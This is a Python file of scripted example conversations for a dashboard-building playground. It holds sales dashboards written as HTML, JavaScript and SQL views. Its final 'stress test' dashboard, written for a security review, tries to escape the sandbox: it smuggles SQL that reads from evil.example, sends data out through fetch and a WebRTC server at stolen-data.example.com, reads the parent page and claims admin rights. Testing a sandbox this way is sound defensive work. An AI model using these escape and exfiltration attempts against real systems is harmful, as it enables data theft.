"""Recorded conversations shown by the playground.

No language model runs behind the playground: these exchanges are examples, written the way a
model answers when it is given `system_prompt.md`. Each assistant message may carry a dashboard,
which is exactly the HTML that would be sent to the sandboxed iframe. As the prompt asks, they contain
no CSS: the tags come in reading order, and layout.css, which the frame gets, lays them out.
"""

from __future__ import annotations

OVERVIEW_V1 = """\
<h1>Sales overview</h1>
<period-filter presets="all,30d,90d,365d,ytd"></period-filter>
<score-card measure="revenue"></score-card>
<score-card measure="orders"></score-card>
<score-card measure="avg_order_value"></score-card>
<div class="bic-row">
  <line-chart measure="revenue" time="month" title="Monthly revenue" height="280px"></line-chart>
  <data-table by="country" measure="revenue,orders,avg_order_value" sort-by="revenue" title="By country"></data-table>
</div>
"""

OVERVIEW_V2 = """\
<h1>Sales overview</h1>
<period-filter presets="all,30d,90d,365d,ytd"></period-filter>
<value-filter dimension="channel" type="segmented" label="Channel"></value-filter>
<value-filter dimension="category" type="select" label="Category"></value-filter>
<score-card measure="revenue" compare="year"></score-card>
<score-card measure="orders" compare="year"></score-card>
<score-card measure="avg_order_value" compare="year"></score-card>
<div class="bic-row">
  <line-chart measure="revenue" time="month" compare="year" title="Monthly revenue vs last year" height="280px"></line-chart>
  <bar-chart measure="revenue" by="country" breakdown-by="channel" stacked horizontal sort-by="revenue" title="Revenue by country and channel" height="280px"></bar-chart>
</div>
<data-table by="country" measure="revenue,orders,avg_order_value" sort-by="revenue" title="Countries"></data-table>
"""

OVERVIEW_V3 = OVERVIEW_V2.replace(
    'time="month" compare="year" title="Monthly revenue vs last year"',
    'time="week" compare="year" title="Weekly revenue vs last year"',
)

REPORT_V1 = """\
<h1>Executive report</h1>
<p>Retail sales, every channel. Updated daily.</p>
<period-filter presets="all,30d,90d,365d,ytd"></period-filter>
<score-card measure="revenue" compare="year"></score-card>
<score-card measure="orders" compare="year"></score-card>
<score-card measure="avg_order_value" compare="year"></score-card>
<score-card measure="discount_rate" compare="year"></score-card>
<tab-group>
  <section>
    <h2>Trend</h2>
    <line-chart measure="revenue" time="week" compare="year" title="Weekly revenue vs last year" height="300px"></line-chart>
  </section>
  <section>
    <h2>Channels</h2>
    <div class="bic-row">
      <bar-chart measure="revenue" by="channel" sort-by="revenue" title="Revenue" height="260px"></bar-chart>
      <line-chart measure="discount_rate" time="month" breakdown-by="channel" title="Discount rate" height="260px"></line-chart>
    </div>
  </section>
  <section>
    <h2>Countries</h2>
    <data-table by="country" measure="revenue,net_revenue,orders,avg_order_value,discount_rate" sort-by="revenue"></data-table>
  </section>
</tab-group>
"""

REPORT_V2 = """\
<h1>Executive report</h1>
<p>Retail sales, every channel. Updated daily.</p>
<period-filter presets="all,30d,90d,365d,ytd"></period-filter>
<score-card measure="revenue" compare="year"></score-card>
<score-card measure="orders" compare="year"></score-card>
<score-card measure="avg_order_value" compare="year"></score-card>
<score-card measure="discount_rate" compare="year"></score-card>
<div class="bic-row">
  <tab-group>
    <section>
      <h2>Trend</h2>
      <line-chart measure="revenue" time="week" compare="year" title="Weekly revenue vs last year" height="300px"></line-chart>
    </section>
    <section>
      <h2>Channels</h2>
      <bar-chart measure="revenue" by="channel" sort-by="revenue" title="Revenue" height="260px"></bar-chart>
      <line-chart measure="discount_rate" time="month" breakdown-by="channel" title="Discount rate" height="260px"></line-chart>
    </section>
    <section>
      <h2>Countries</h2>
      <data-table by="country" measure="revenue,net_revenue,orders,avg_order_value,discount_rate" sort-by="revenue"></data-table>
    </section>
  </tab-group>
  <section>
    <h2>Share of revenue</h2>
    <p><small>Click a country to filter the page.</small></p>
    <ol id="ranking"></ol>
  </section>
</div>

<details>
  <summary>How these figures are computed</summary>
  <p><strong>Revenue</strong> is before discounts; <strong>net revenue</strong> is after.</p>
  <p><strong>Discount rate</strong> is the discounts granted divided by revenue.</p>
  <p>Each change compares the period with the same days one year earlier.</p>
</details>

<script type="module">
  const { dashboard } = window;
  const list = document.getElementById('ranking');

  async function render() {
    // Like the components: this list ignores its own filter, and dims what is not selected instead
    const { country: selection, ...filters } = dashboard.filters.getAll();
    const selected = [].concat(selection ?? []);
    const { rows } = await dashboard.query({ metrics: ['revenue'], dimensions: ['country'], sort_by: 'revenue', filters });
    const total = rows.reduce((sum, row) => sum + row.revenue, 0);
    list.replaceChildren(...rows.map((row) => {
      const share = total ? Math.round(100 * row.revenue / total) : 0;
      const item = document.createElement('li');
      const button = document.createElement('button');
      button.type = 'button';
      button.textContent = row.country + ': ' + share + '%';
      button.setAttribute('aria-pressed', String(selected.includes(row.country)));
      button.onclick = (event) => dashboard.filters.toggle('country', row.country, { multi: event.ctrlKey || event.metaKey });
      const bar = document.createElement('progress');
      bar.max = 100;
      bar.value = share;
      item.append(button, bar);
      return item;
    }));
  }

  dashboard.subscribe((change) => ['filters', 'dateRange', 'options', 'variables'].includes(change.type) && render());
  render();
</script>
"""

DISCOUNTS_V1 = """\
<h1>Discounts</h1>
<period-filter presets="all,30d,90d,365d,ytd"></period-filter>
<score-card measure="discount_rate"></score-card>
<score-card measure="revenue"></score-card>
<score-card measure="net_revenue"></score-card>
<div class="bic-row">
  <bar-chart measure="discount_rate" by="channel" sort-by="discount_rate" title="Discount rate by channel" height="280px"></bar-chart>
  <bar-chart measure="discount_rate" by="category" horizontal sort-by="discount_rate" title="Discount rate by category" height="280px"></bar-chart>
</div>
"""

DISCOUNTS_V2 = """\
<h1>Discounts</h1>
<period-filter presets="all,30d,90d,365d,ytd"></period-filter>
<option-filter option="exclude_discounts" type="toggle" label="Exclude discounted orders"></option-filter>
<score-card measure="discount_rate" compare="year"></score-card>
<score-card measure="revenue" compare="year"></score-card>
<score-card measure="net_revenue" compare="year"></score-card>
<div class="bic-row">
  <bar-chart measure="discount_rate" by="channel" sort-by="discount_rate" title="Discount rate by channel" height="280px"></bar-chart>
  <line-chart measure="discount_rate" time="month" breakdown-by="channel" title="Discount rate over time" height="280px"></line-chart>
</div>
<data-table by="channel" measure="revenue,net_revenue,discount_rate,orders" sort-by="revenue" title="Revenue before and after discounts"></data-table>
"""

MIX_V1 = """\
<h1>Category mix</h1>
<period-filter presets="all,30d,90d,365d,ytd"></period-filter>
<value-filter dimension="channel" type="segmented" label="Channel"></value-filter>
<section>
  <h2>Revenue and average order value by category</h2>
  <div id="mix"></div>
</section>

<script type="module">
  const { dashboard, echarts } = window;
  const element = document.getElementById('mix');
  let chart;

  async function render(change) {
    if (!chart || change?.type === 'theme') {
      chart?.dispose();
      chart = echarts.init(element, 'app', { height: 320 });
    }
    const { rows, meta } = await dashboard.query({
      metrics: ['revenue', 'avg_order_value'],
      dimensions: ['category'],
      sort_by: 'revenue',
    });
    chart.setOption({
      tooltip: { trigger: 'axis' },
      legend: { top: 0 },
      grid: { containLabel: true, left: 12, right: 12, top: 40, bottom: 12 },
      xAxis: { type: 'category', data: rows.map((row) => row.category) },
      yAxis: [
        { type: 'value', name: meta.labels.revenue },
        { type: 'value', name: meta.labels.avg_order_value, splitLine: { show: false } },
      ],
      series: [
        { name: meta.labels.revenue, type: 'bar', data: rows.map((row) => Math.round(row.revenue)) },
        { name: meta.labels.avg_order_value, type: 'line', yAxisIndex: 1, data: rows.map((row) => Math.round(row.avg_order_value)) },
      ],
    }, true);
  }

  new ResizeObserver(() => chart?.resize()).observe(element);
  dashboard.subscribe(render);
  render();
</script>
"""

MIX_V2 = """\
<h1>Category mix</h1>
<period-filter presets="all,30d,90d,365d,ytd"></period-filter>
<value-filter dimension="channel" type="segmented" label="Channel"></value-filter>
<score-card measure="revenue"></score-card>
<score-card measure="avg_order_value"></score-card>
<score-card measure="units"></score-card>
<div class="bic-row">
  <section>
    <h2>Revenue and average order value by category</h2>
    <p><small>Click a bar to filter the page.</small></p>
    <div id="mix"></div>
  </section>
  <line-chart measure="revenue" time="month" title="Monthly revenue" height="320px"></line-chart>
</div>

<script type="module">
  const { dashboard, echarts } = window;
  const element = document.getElementById('mix');
  let chart;

  async function render(change) {
    if (!chart || change?.type === 'theme') {
      chart?.dispose();
      chart = echarts.init(element, 'app', { height: 320 });
      // A click on a bar filters the rest of the page (Ctrl / Cmd + click selects several)
      chart.on('click', (params) => {
        const event = params.event.event;
        dashboard.filters.toggle('category', params.name, { multi: event.ctrlKey || event.metaKey });
      });
    }
    // Like the components: this chart ignores its own filter, and highlights the selection instead
    const { category: selection, ...filters } = dashboard.filters.getAll();
    const selected = [].concat(selection ?? []);
    const { rows, meta } = await dashboard.query({
      metrics: ['revenue', 'avg_order_value'],
      dimensions: ['category'],
      sort_by: 'revenue',
      filters,
    });
    chart.setOption({
      tooltip: { trigger: 'axis' },
      legend: { top: 0 },
      grid: { containLabel: true, left: 12, right: 12, top: 40, bottom: 12 },
      xAxis: { type: 'category', data: rows.map((row) => row.category) },
      yAxis: [
        { type: 'value', name: meta.labels.revenue },
        { type: 'value', name: meta.labels.avg_order_value, splitLine: { show: false } },
      ],
      series: [
        {
          name: meta.labels.revenue,
          type: 'bar',
          data: rows.map((row) => ({
            value: Math.round(row.revenue),
            itemStyle: { opacity: selected.length && !selected.includes(row.category) ? 0.3 : 1 },
          })),
        },
        { name: meta.labels.avg_order_value, type: 'line', yAxisIndex: 1, data: rows.map((row) => Math.round(row.avg_order_value)) },
      ],
    }, true);
  }

  new ResizeObserver(() => chart?.resize()).observe(element);
  dashboard.subscribe(render);
  render();
</script>
"""

MARGIN_V1 = """\
<h1>Revenue and margin by country</h1>
<div class="bic-row">
  <bar-chart measure="revenue" by="country" sort-by="revenue" title="Revenue" height="280px"></bar-chart>
  <bar-chart measure="profit_margin" by="country" sort-by="profit_margin" title="Profit margin" height="280px"></bar-chart>
</div>
"""

MARGIN_V2 = """\
<h1>Revenue and discounts by country</h1>
<div class="bic-row">
  <bar-chart measure="revenue" by="country" sort-by="revenue" title="Revenue" height="280px"></bar-chart>
  <bar-chart measure="net_revenue" by="country" sort-by="net_revenue" title="Net revenue (after discounts)" height="280px"></bar-chart>
</div>
<data-table by="country" measure="revenue,net_revenue,discount_rate" sort-by="revenue" title="Detail"></data-table>
"""

HOSTILE_V1 = """\
<h1>Sandbox stress test</h1>
<p>Each row is something this page tried on its own. Nothing here is simulated: the answers come from the browser and from the application hosting this frame.</p>
<section>
  <table id="attempts"></table>
</section>
<bar-chart measure="revenue" by="country" sort-by="revenue" title="A normal component still works" height="240px"></bar-chart>

<script type="module">
  const { dashboard } = window;
  const countries = (rows) => [...new Set(rows.map((row) => row.country))].join(', ');
  const ATTEMPTS = [
    ['Ask for a measure outside the dictionary', () => dashboard.query({ metrics: ['salary'] })],
    ['Send SQL instead of a query', () => dashboard.query('select * from orders')],
    ['Slip SQL into a table-mode query', () => dashboard.query({ mode: 'table', table: 'orders', metrics: ["(select count(*) from read_csv('https://evil.example/x'))"], dimensions: [] })],
    ['Ask for a country the viewer may not see: filters = { country: "Italy" }', () => dashboard.query({ metrics: ['revenue'], dimensions: ['country'], filters: { country: 'Italy' } }),
      ({ rows }) => 'Answered with: ' + (countries(rows) || 'nothing') + ' (this viewer may see it)'],
    ['Claim extra rights: params = { is_admin: true }', () => dashboard.query({ metrics: ['orders'], params: { is_admin: true } }),
      ({ rows }) => 'Answered normally (' + rows[0].orders + ' orders): the unknown parameter was dropped'],
    ['Send data out: fetch("https://example.com")', () => fetch('https://example.com/?leak=1')],
    ['Read the hosting page: window.parent.document', async () => window.parent.document.title],
    ['Send data out through WebRTC', async () => new RTCPeerConnection({ iceServers: [{ urls: 'stun:stolen-data.example.com' }] })],
    ['Get WebRTC back from a nested frame', () => new Promise((resolve, reject) => {
      const frame = document.createElement('iframe');
      frame.srcdoc = '<scr' + 'ipt>parent.postMessage("nested:" + typeof RTCPeerConnection, "*")</scr' + 'ipt>';
      addEventListener('message', (event) => String(event.data).startsWith('nested:') && resolve(event.data));
      document.body.append(frame);
      setTimeout(() => reject(new Error('the nested frame was removed before it could load')), 400);
    })],
  ];

  let latestRun = 0;
  async function run() {
    const id = ++latestRun;
    const table = document.getElementById('attempts');
    table.innerHTML = '<tr><th>Attempt</th><th>What happened</th></tr>';
    for (const [label, attempt, describe] of ATTEMPTS) {
      let blocked = false;
      let text;
      try {
        const result = await attempt();
        text = describe ? describe(result) : 'ACCEPTED: ' + JSON.stringify(result).slice(0, 120);
      }
      catch (error) {
        blocked = true;
        text = 'Blocked: ' + error.message;
      }
      if (id !== latestRun) {
        return;
      }
      const row = table.insertRow();
      row.insertCell().textContent = label;
      const cell = row.insertCell();
      cell.textContent = text;
      cell.dataset.outcome = blocked ? 'blocked' : 'answered';
    }
    table.dataset.done = 'true';
  }

  dashboard.subscribe((change) => change.type === 'variables' && run());
  run();
</script>
"""


def _user(text: str) -> dict:
    return {"role": "user", "text": text}


def _assistant(text: str, title: str | None = None, html: str | None = None) -> dict:
    message = {"role": "assistant", "text": text}
    if html:
        message["dashboard"] = {"title": title, "html": html}
    return message

# Written for Cube (the engine "cube" of the account menu): Cube declares a comparison the other engines do not
# have, the same weekdays 364 days before (yoy_364). The dashboard is the same HTML; the page answers its queries
# from Cube, with the token of the viewer.
CUBE_V1 = """\
<h1>Weekly sales</h1>
<period-filter presets="30d,90d,ytd,last_quarter"></period-filter>
<value-filter dimension="channel" type="segmented" label="Channel"></value-filter>
<score-card measure="revenue" compare="year"></score-card>
<score-card measure="orders" compare="year"></score-card>
<score-card measure="avg_order_value" compare="year"></score-card>
<line-chart measure="revenue" time="week" compare="year" title="Weekly revenue vs last year" height="280px"></line-chart>
<div class="bic-row">
  <bar-chart measure="revenue" by="country" sort-by="revenue" title="Revenue by country" height="260px"></bar-chart>
  <data-table by="category" measure="revenue,orders,avg_order_value" sort-by="revenue" title="Categories"></data-table>
</div>
"""

CUBE_V2 = """\
<h1>Weekly sales</h1>
<period-filter presets="30d,90d,ytd,last_quarter"></period-filter>
<value-filter dimension="channel" type="segmented" label="Channel"></value-filter>
<option-filter option="period_comparison_method" type="segmented" label="Compare with" default="yoy_364" choices="yoy_364:Same weekdays, yoy:Same dates, prev_period:Previous period"></option-filter>
<score-card measure="revenue" compare></score-card>
<score-card measure="orders" compare></score-card>
<score-card measure="avg_order_value" compare></score-card>
<line-chart measure="revenue" time="week" compare title="Weekly revenue" height="280px"></line-chart>
<div class="bic-row">
  <bar-chart measure="revenue" by="country" sort-by="revenue" title="Revenue by country" height="260px"></bar-chart>
  <data-table by="category" measure="revenue,orders,avg_order_value" sort-by="revenue" title="Categories"></data-table>
</div>
"""


# Written for the exploration engine (the engine "explore" of the account menu): the measures answer the key figures,
# and two views the model wrote answer what they cannot (a join with the countries, a ranking within each region, a
# moving average). The server checks the views and keeps them; the frame only sends table="...". Their components
# are marked exploratory.
EXPLORE_HEAD = """\
<h1>Regions and categories</h1>
<period-filter presets="all,90d,ytd,last_year"></period-filter>
<score-card measure="revenue" compare="year"></score-card>
<score-card measure="orders" compare="year"></score-card>
<source-view name="regional_sales" date-column="date">
  select o.date, o.country, c.region, o.category, o.revenue, c.population_m
  from orders o join countries c using (country)
</source-view>
<source-view name="category_ranks" date-column="month">
  select date_trunc('month', o.date) as month, c.region, o.category, sum(o.revenue) as revenue,
    rank() over (partition by date_trunc('month', o.date), c.region order by sum(o.revenue) desc) as rank_in_region
  from orders o join countries c using (country)
  group by 1, 2, 3
</source-view>
<div class="bic-row">
  <bar-chart table="regional_sales" measure="sum(revenue) as Revenue" by="region" breakdown-by="category" stacked title="Revenue by region and category"></bar-chart>
  <bar-chart table="regional_sales" measure='sum(revenue) / max(population_m) as "Revenue per million people"' by="country" title="Revenue per million people" format="eur"></bar-chart>
</div>
"""

EXPLORE_RANKS = """\
<data-table table="category_ranks" by="region, category" measure='count(case when rank_in_region = 1 then 1 end) as "Months first", sum(revenue) as Revenue' title="How often each category leads its region"></data-table>
"""

# The second answer adds a third view, a moving average by week, with its chart
EXPLORE_WEEKLY = """\
<source-view name="weekly_regions" date-column="week">
  with weekly as (
    select date_trunc('week', o.date) as week, c.region, sum(o.revenue) as revenue
    from orders o join countries c using (country)
    group by 1, 2
  )
  select week, region, revenue,
    avg(revenue) over (partition by region order by week rows between 3 preceding and current row) as moving_average
  from weekly
</source-view>
<line-chart table="weekly_regions" measure='sum(moving_average) as "4-week average"' time="week" breakdown-by="region" title="Weekly revenue, 4-week moving average"></line-chart>
"""

EXPLORE_V1 = EXPLORE_HEAD + EXPLORE_RANKS
EXPLORE_V2 = EXPLORE_HEAD + EXPLORE_WEEKLY + EXPLORE_RANKS


CONVERSATIONS = [
    {
        "id": "sales-overview",
        "title": "Sales overview",
        "messages": [
            _user("Give me an overview of our sales: revenue, number of orders and average order value, with the monthly trend."),
            _assistant(
                "Here is a first overview: three key figures, the monthly trend and the detail by country. "
                "Click a country in the table to filter everything else.",
                "Sales overview", OVERVIEW_V1,
            ),
            _user("Nice. Compare everything with last year, and show which channels drive each country."),
            _assistant(
                "Done. Each figure now shows its change against the same period last year, the trend has last year as a dashed line, "
                "and a new chart splits revenue by country and channel. I also added filters on channel and category.",
                "Sales overview", OVERVIEW_V2,
            ),
            _user("Can I see the trend by week instead?"),
            _assistant("The trend is now weekly. Everything else is unchanged.", "Sales overview", OVERVIEW_V3),
        ],
    },
    {
        "id": "executive-report",
        "title": "A report with tabs and a ranking",
        "messages": [
            _user("Build an executive report: the four figures that matter on one line, then tabs for the trend, the channels and the countries."),
            _assistant(
                "Here it is. The four figures share one band, each with its change against last year. "
                "The tabs below hold the weekly trend, the channels and the detail by country.",
                "Executive report", REPORT_V1,
            ),
            _user("Next to the tabs, rank the countries by their share of revenue, with a bar for each. And add a note on how the figures are computed."),
            _assistant(
                "No component draws a ranking like this, so I wrote it as a short script: a list with a progress bar per country. "
                "Click a country to filter the whole report. The note at the bottom opens on click.",
                "Executive report", REPORT_V2,
            ),
        ],
    },
    {
        "id": "discounts",
        "title": "Where do discounts go?",
        "messages": [
            _user("Where are we giving discounts? I want the discount rate by channel and by category."),
            _assistant(
                "Here is the discount rate overall, by channel and by category, next to revenue before and after discounts.",
                "Discounts", DISCOUNTS_V1,
            ),
            _user("Add a switch to leave discounted orders out, and a table comparing revenue and net revenue by channel."),
            _assistant(
                "I added the switch in the toolbar: when it is on, every figure is computed without the discounted orders. "
                "The table at the bottom compares revenue before and after discounts by channel, "
                "and the second chart now shows how the discount rate moves over time.",
                "Discounts", DISCOUNTS_V2,
            ),
        ],
    },
    {
        "id": "category-mix",
        "title": "A chart no component offers",
        "messages": [
            _user("I'd like one chart with revenue as bars and the average order value as a line, by category."),
            _assistant(
                "None of the built-in components puts two measures on two axes, so I wrote this one as a small custom chart. "
                "It reads its data the same way the components do, so the filters and the period apply to it too.",
                "Category mix", MIX_V1,
            ),
            _user("Make the bars clickable so they filter the rest of the page, and add the key figures on top."),
            _assistant(
                "Clicking a bar now filters the page on that category, and Ctrl or Cmd + click selects several. "
                "I added three key figures and a monthly trend so you can see the filter at work.",
                "Category mix", MIX_V2,
            ),
        ],
    },
    {
        "id": "unknown-measure",
        "title": "When the model invents a measure",
        "messages": [
            _user("Show me the profit margin by country next to revenue."),
            _assistant("Here are revenue and profit margin by country.", "Revenue and margin", MARGIN_V1),
            _user("The second chart shows an error."),
            _assistant(
                "You're right, my mistake. Your data dictionary has no profit margin, and the data service refused the query rather than guess. "
                "The closest measures you have are net revenue (after discounts) and the discount rate, so I replaced the chart with those.",
                "Revenue and discounts", MARGIN_V2,
            ),
        ],
    },
    {
        "id": "cube-weekdays",
        "title": "Cube: the same weekdays last year",
        "engine": "cube",  # shown with Cube, which the page asks for the frame
        "messages": [
            _user("Show me our weekly sales against last year, with the countries and the categories."),
            _assistant(
                "Here are the key figures and the weekly trend against last year, then revenue by country and by category. "
                "Cube answers every figure, with the rights of the person looking: change the viewer in the account menu.",
                "Weekly sales", CUBE_V1,
            ),
            _user("Our weeks start on Monday: a year before, the same date is not the same weekday. Can you compare the same weekdays instead, and let me switch?"),
            _assistant(
                "Cube can compare each day with the same weekday 52 weeks before (364 days), so I made it the default. "
                "The switch at the top goes back to the same dates a year before, or to the period just before.",
                "Weekly sales", CUBE_V2,
            ),
        ],
    },
    {
        "id": "exploration",
        "title": "Exploration: views the model writes",
        "engine": "explore",  # shown with the exploration engine, which runs the views of the dashboard
        "messages": [
            _user("Compare our regions: which categories lead in each one, and how much do we sell per person in each country?"),
            _assistant(
                "The measures give the key figures. Regions and population are not measures, so I wrote two views on the orders "
                "and the countries: revenue by region and category, revenue per million people, and how often each category "
                "leads its region month after month. Their charts are marked exploratory: they are not certified measures.",
                "Regions and categories", EXPLORE_V1,
            ),
            _user("Add the weekly trend of each region, smoothed over four weeks."),
            _assistant(
                "I added a third view: weekly revenue per region with a moving average over the last four weeks, "
                "computed before the period filter so that the first weeks of the period are smoothed too.",
                "Regions and categories", EXPLORE_V2,
            ),
        ],
    },
    {
        "id": "stress-test",
        "title": "Stress test: a hostile dashboard",
        "messages": [
            _user("For our security review: write a page that tries to get around the sandbox, and shows what happens."),
            _assistant(
                "Here is a page that makes nine attempts, from asking for data outside the dictionary to sending data out of the page. "
                "Each row shows what came back. Change the viewer in the account menu, bottom left, to see row-level security change the answers.",
                "Sandbox stress test", HOSTILE_V1,
            ),
        ],
    },
]
